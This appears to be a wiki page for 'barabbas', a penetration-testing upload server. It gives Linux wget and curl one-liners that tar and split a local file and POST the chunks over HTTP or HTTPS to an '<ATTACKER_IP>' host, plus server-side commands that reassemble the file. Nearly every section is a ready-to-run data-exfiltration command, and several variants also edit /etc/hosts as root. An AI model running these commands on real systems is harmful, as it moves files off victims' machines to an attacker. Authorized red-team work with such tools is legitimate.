# Linux CLI clients

This chapter documents CLI client configurations of Linux-based OS system tools, pre-installed on (most) major distributions, which can be used to upload files, using HTTP.
This list is by no means comprehensive. Many alternatives exist, on top of the most commonly encountered options, listed here. The same applies to the methods documented here (i.e. the clients, documented here, may be used in different/additional ways, to achieve the same goal).
This list may be updated/expanded.

Tested environments:
  * Debian 10 + Python 3.7.3
  * Ubuntu 20.04 LTS + Python 3.8.5

NOTES:
* all commands require modifying variable values, marked with angle brackets (e.g. ```TARGET_FILE="<LOCAL_FILE_NAME>"``` ➔ ```TARGET_FILE="data.csv"```)
  * user-specified variables are defined at the start of each one-line command (up until ```echo '[*] STARTING FILE UPLOAD'```; modify these)
* in order to transfer more than one file at once, copy all target files into a writable directory and compress it (e.g. using ```tar```, ```zip```, ```gzip``` or any other available file archiving tool), into one file and upload that file
  * alternatively, modify the respective client command, as required
* all client configurations follow the same process
  * HTTP: (if applicable,) generate data boundary marker ➔ compress target file using ```tar``` ➔ split TAR.GZ file in chunks ➔ (if applicable,) construct POST body for each TAR.GZ file chunk ➔ upload each TAR.GZ file chunk, using specified client; display server response ➔ calculate MD5 checksum of each TAR.GZ file chunk; delete all temporary files ➔ delete TAR.GZ file; calculate MD5 checksum of target file
  * HTTPS: (if applicable,) obtain and process X.509 certificate ➔ (if applicable,) save X.509 certificate, locally; display relevant details ➔ (if applicable,) modify ```hosts``` file ➔ (if applicable,) generate data boundary marker ➔ compress target file using ```tar``` ➔ split TAR.GZ file in chunks ➔ (if applicable,) construct POST body for each TAR.GZ file chunk ➔ upload each TAR.GZ file chunk, using specified client; display server response ➔ calculate MD5 checksum of each TAR.GZ file chunk; delete all temporary files ➔ (if applicable,) restore ```hosts``` file ➔ (if applicable,) delete locally saved X.509 certificate ➔ delete TAR.GZ file; calculate MD5 checksum of target file
* all commands, listed here, have been tested and should cover most commonly encountered environments/scenarios
  * additionally adapt (i.e. modify/fine tune), if/where required
    * if ```head``` and/or ```tr``` command(s) are not available, use a static marker
    * if the ```tar``` command is not available, use another available file archiving tool
    * if required, change chunk size
* server may get stuck (i.e. become unresponsive/disfunctional), during consecutive uploads of large files
  * during testing, all such encountered issues were successfully solved, via server restart
* for the sake of providing a better overview on this page, (only) two sets of screenshots are provided, per client (instead of providing them for each available command)
  * one for the most secure client configuration, for scenarios with local administrative privileges available
  * one for the most secure client configuration, for scenarios with no local administrative privileges available
  * since less secure configurations are derived from more secure configurations, those screenshots should suffice (i.e. provide a picture)

## Client overview

* ```wget```
  * encountered very often, across various distributions, by default
  * at the time of writing, ```wget``` does not support POST-ing data using ```multipart/form-data```
    * solved, by manually constructing the POST request body and adding required HTTP request headers
  * for X.509 certificate validation to work, its Common Name field must contain a locally DNS-resolvable hostname/FQDN
    * solved, by modifying the ```hosts``` file (requires local administrative privileges)
  * works good/reliable
    * specifying credentials via readily available arguments resulted with occasional errors, as observed during testing
      * workaround - manually add HTTP ```Authorization``` request header
  * fast

* ```curl```
  * encountered not that often, across various distributions, by default
    * popular/widely-used tool - often additionally installed
  * for X.509 certificate validation to work, its Common Name field must contain one of the following:
    * a locally DNS-resolvable hostname/FQDN
      * solved, by modifying the ```hosts``` file (requires local administrative privileges)
    * the IP address of the listening network interface (that is being accessed)
      * does not require local administrative privileges
  * works good/reliable
  * decent speed (slower, compared to ```wget```)

## ```wget```

### HTTPS; authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --ca-certificate="/tmp/cert.crt" --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_check_2.jpg">
</p>

### HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --no-check-certificate --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_no_check_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_wget_https_authn_no_check_2.jpg">
</p>

### HTTPS; no authentication - check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --ca-certificate="/tmp/cert.crt" --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --no-check-certificate --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --header="Content-type: multipart/form-data boundary=$marker" --header="Authorization: Basic "$(echo -n $USERNAME:$PASSWORD | base64) --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; marker=$(tr -dc a-f0-9 </dev/urandom | head -c 32); tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do echo -e '--------------------------'$marker'\nContent-Disposition: form-data; name="file"; filename="'$compr_file_chunk'"\nContent-Type: application/octet-stream\n' > /tmp/temp_file_wget; cat $compr_file_chunk >> /tmp/temp_file_wget; echo -e "\n--------------------------$marker--" >> /tmp/temp_file_wget; wget -qO- --header="Content-type: multipart/form-data boundary=$marker" --post-file /tmp/temp_file_wget $URI | grep -Eo 'FILE UPLOADED: .*)'; rm /tmp/temp_file_wget; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

## ```curl```

### HTTPS; authentication - check certificate - CN contains hostname

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_hostname_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_hostname_2.jpg">
</p>

### HTTPS; authentication - check certificate - CN contains IP address

1. [SERVER] - setup web server
```
sudo su
barabbas -cn "<ATTACKER_IP>"
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_ip_1.jpg">
</p>

<p align="center">
  <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/barabbas_client_linux_curl_https_authn_check_ip_2.jpg">
</p>

### HTTPS; authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl -k -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTPS; no authentication - check certificate - CN contains hostname

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file - run with **local administrative privileges**
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; HOSTNAME=$(echo "$x509_info" | grep "Issuer:" | tr -d " " | cut -d "=" -f7); URI="https://$HOSTNAME:$PORT/"; hosts_entry=$IP' '$HOSTNAME; sed -i '$a\'"${hosts_entry}"'' /etc/hosts; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; sed -i -z 's/'"${hosts_entry}\n"'//g' /etc/hosts; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTPS; no authentication - check certificate - CN contains IP address

1. [SERVER] - setup web server
```
sudo su
barabbas -da -cn "<ATTACKER_IP>"
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; echo | openssl s_client -connect $IP:$PORT |& openssl x509 -out /tmp/cert.crt; echo; openssl x509 -fingerprint -sha256 -in /tmp/cert.crt -noout; x509_info=$(openssl x509 -in /tmp/cert.crt -text | grep "Issuer:" -A4); echo "$x509_info"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl --cacert /tmp/cert.crt -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm /tmp/cert.crt; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTPS; no authentication - no check certificate

1. [SERVER] - setup web server
```
sudo su
barabbas -da
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="https://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s --ssl -k -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTP; authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; USERNAME="<USERNAME>"; PASSWORD="<PASSWORD>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s -u $USERNAME:$PASSWORD -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```

### HTTP; no authentication

1. [SERVER] - setup web server
```
sudo su
barabbas -da -de -p <PORT>
```
2. [CLIENT] - upload file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; IP="<ATTACKER_IP>"; PORT="<PORT>"; echo '[*] STARTING FILE UPLOAD'; URI="http://$IP:$PORT/"; tar -cvzf $TARGET_FILE.tar.gz $TARGET_FILE > /dev/null; split -b 50M $TARGET_FILE.tar.gz "$TARGET_FILE.tar.gz.part"; echo; for compr_file_chunk in $(ls -1 $TARGET_FILE.tar.gz.part*); do curl -s -F "file=@"$compr_file_chunk $URI | grep -Eo 'FILE UPLOADED: .*)'; md5sum $compr_file_chunk; echo; rm $compr_file_chunk; done; rm $TARGET_FILE.tar.gz; md5sum $TARGET_FILE
```
3. [SERVER] - assemble target file
```
TARGET_FILE="<LOCAL_FILE_NAME>"; cat $TARGET_FILE.tar.gz.parta* > $TARGET_FILE.tar.gz; rm $TARGET_FILE.tar.gz.parta*; tar -xvf $TARGET_FILE.tar.gz > /dev/null; echo; md5sum $TARGET_FILE; rm $TARGET_FILE.tar.gz
```